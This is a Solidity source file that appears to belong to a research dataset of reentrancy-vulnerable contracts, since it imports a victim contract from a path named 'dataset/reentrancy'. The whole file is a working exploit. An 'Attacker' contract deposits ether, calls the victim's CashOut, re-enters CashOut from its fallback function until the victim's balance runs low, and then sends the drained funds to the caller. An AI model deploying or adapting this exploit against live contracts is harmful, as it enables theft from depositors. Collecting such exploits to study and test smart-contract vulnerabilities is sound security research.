pragma solidity ^0.4.24;
import "../dataset/reentrancy/0x7a8721a9d64c74da899424c1b52acbf58ddc9782.sol";

contract Attacker {
    PrivateDeposit public victim;
    uint public amount;

    function Attacker(address _victim) public payable {
        victim = PrivateDeposit(_victim);
    }

    function attack() public payable {
        amount = msg.value;
        victim.Deposit.value(msg.value)();
        victim.CashOut(amount);
    }

    function() public payable {
        if (address(victim).balance >= amount) {
            victim.CashOut(amount);
        }
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }
}
